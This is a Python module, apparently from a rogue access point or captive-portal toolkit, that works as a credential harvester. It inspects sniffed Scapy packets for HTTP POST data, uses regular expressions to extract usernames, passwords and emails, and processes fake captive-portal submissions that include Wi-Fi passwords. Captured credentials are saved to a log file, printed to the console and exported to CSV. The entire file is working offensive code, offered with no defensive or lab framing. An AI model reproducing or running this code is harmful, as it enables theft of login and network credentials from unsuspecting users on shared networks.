#!/usr/bin/env python3
"""
Credential Harvester Module
Extracts and stores credentials from captured packets
"""

import os
import re
from datetime import datetime
from urllib.parse import unquote


class CredentialHarvester:
    def __init__(self):
        self.credentials = []
        self.log_file = "logs/captured_creds.txt"
        self.ensure_log_directory()
        
    def ensure_log_directory(self):
        """Ensure logs directory exists"""
        os.makedirs("logs", exist_ok=True)
    
    def process_packet(self, packet):
        """
        Process packet and extract credentials
        :param packet: Scapy packet object
        """
        try:
            # Check for HTTP traffic
            if packet.haslayer('Raw'):
                payload = packet['Raw'].load.decode('utf-8', errors='ignore')
                
                # Check for POST requests with credentials
                if 'POST' in payload:
                    creds = self.extract_http_credentials(payload, packet)
                    if creds:
                        self.save_credential(creds)
                        
        except Exception as e:
            pass  # Silently ignore packet processing errors
    
    def extract_http_credentials(self, payload, packet):
        """
        Extract credentials from HTTP POST data
        :param payload: HTTP payload string
        :param packet: Scapy packet
        :return: Dictionary of credential data or None
        """
        # Get source and destination IPs
        src_ip = packet['IP'].src if packet.haslayer('IP') else "Unknown"
        dst_ip = packet['IP'].dst if packet.haslayer('IP') else "Unknown"
        
        # Common credential field patterns
        patterns = {
            'username': r'(?:user(?:name)?|login|email|account)=([^&\s]+)',
            'password': r'(?:pass(?:word)?|pwd|key)=([^&\s]+)',
            'email': r'(?:email|e-mail)=([^&\s]+)',
        }
        
        credentials = {
            'timestamp': datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            'src_ip': src_ip,
            'dst_ip': dst_ip,
            'type': 'HTTP POST'
        }
        
        found = False
        
        # Try to extract credentials using patterns
        for field, pattern in patterns.items():
            match = re.search(pattern, payload, re.IGNORECASE)
            if match:
                value = unquote(match.group(1))
                credentials[field] = value
                found = True
        
        return credentials if found else None
    
    def save_credential(self, cred):
        """
        Save credential to memory and log file
        :param cred: Credential dictionary
        """
        # Add to memory
        self.credentials.append(cred)
        
        # Write to log file
        try:
            with open(self.log_file, 'a') as f:
                f.write("\n" + "="*60 + "\n")
                f.write(f"[CREDENTIAL CAPTURED]\n")
                f.write(f"Timestamp: {cred['timestamp']}\n")
                f.write(f"Source IP: {cred['src_ip']}\n")
                f.write(f"Destination IP: {cred['dst_ip']}\n")
                f.write(f"Type: {cred['type']}\n")
                
                for key, value in cred.items():
                    if key not in ['timestamp', 'src_ip', 'dst_ip', 'type']:
                        f.write(f"{key.capitalize()}: {value}\n")
                
                f.write("="*60 + "\n")
        except Exception as e:
            print(f"[!] Error saving to log: {e}")
        
        # Print to console
        print(f"\n[!] CREDENTIAL CAPTURED!")
        print(f"    Time: {cred['timestamp']}")
        print(f"    Source: {cred['src_ip']}")
        for key, value in cred.items():
            if key not in ['timestamp', 'src_ip', 'dst_ip', 'type']:
                print(f"    {key.capitalize()}: {value}")
    
    def display_credentials(self):
        """Display all captured credentials"""
        if not self.credentials:
            print("\n[!] No credentials captured yet")
            return
        
        print(f"\n{'='*60}")
        print(f"[*] CAPTURED CREDENTIALS SUMMARY")
        print(f"{'='*60}")
        print(f"Total captured: {len(self.credentials)}\n")
        
        for i, cred in enumerate(self.credentials, 1):
            print(f"[{i}] {cred['timestamp']} - {cred['src_ip']}")
            for key, value in cred.items():
                if key not in ['timestamp', 'src_ip', 'dst_ip', 'type']:
                    print(f"    {key.capitalize()}: {value}")
            print()
        
        print(f"{'='*60}")
        print(f"[*] Credentials saved to: {self.log_file}")
        print(f"{'='*60}\n")
    
    def process_captive_portal_data(self, request_data):
        """
        Process data submitted through captive portal
        :param request_data: Dictionary of form data
        """
        credentials = {
            'timestamp': datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            'src_ip': request_data.get('ip', 'Unknown'),
            'dst_ip': 'Captive Portal',
            'type': 'Captive Portal'
        }
        
        # Extract relevant fields
        for key, value in request_data.items():
            if key.lower() in ['password', 'pass', 'pwd', 'username', 'user', 
                              'email', 'ssid', 'network']:
                credentials[key.lower()] = value
        
        if len(credentials) > 4:  # More than just the base fields
            self.save_credential(credentials)
            return True
        
        return False
    
    def export_to_csv(self, filename="captured_creds.csv"):
        """
        Export credentials to CSV file
        :param filename: Output filename
        """
        if not self.credentials:
            print("[!] No credentials to export")
            return False
        
        try:
            import csv
            
            # Get all unique keys
            all_keys = set()
            for cred in self.credentials:
                all_keys.update(cred.keys())
            
            fieldnames = sorted(list(all_keys))
            
            with open(filename, 'w', newline='') as f:
                writer = csv.DictWriter(f, fieldnames=fieldnames)
                writer.writeheader()
                writer.writerows(self.credentials)
            
            print(f"[✓] Credentials exported to {filename}")
            return True
            
        except Exception as e:
            print(f"[!] Export error: {e}")
            return False
    
    def clear_credentials(self):
        """Clear all captured credentials from memory"""
        self.credentials.clear()
        print("[*] Credentials cleared from memory")
    
    def get_statistics(self):
        """Get statistics about captured credentials"""
        if not self.credentials:
            return {
                'total': 0,
                'by_type': {},
                'by_source': {}
            }
        
        stats = {
            'total': len(self.credentials),
            'by_type': {},
            'by_source': {}
        }
        
        for cred in self.credentials:
            # Count by type
            cred_type = cred.get('type', 'Unknown')
            if cred_type not in stats['by_type']:
                stats['by_type'][cred_type] = 0
            stats['by_type'][cred_type] += 1
            
            # Count by source IP
            src = cred.get('src_ip', 'Unknown')
            if src not in stats['by_source']:
                stats['by_source'][src] = 0
            stats['by_source'][src] += 1
        
        return stats
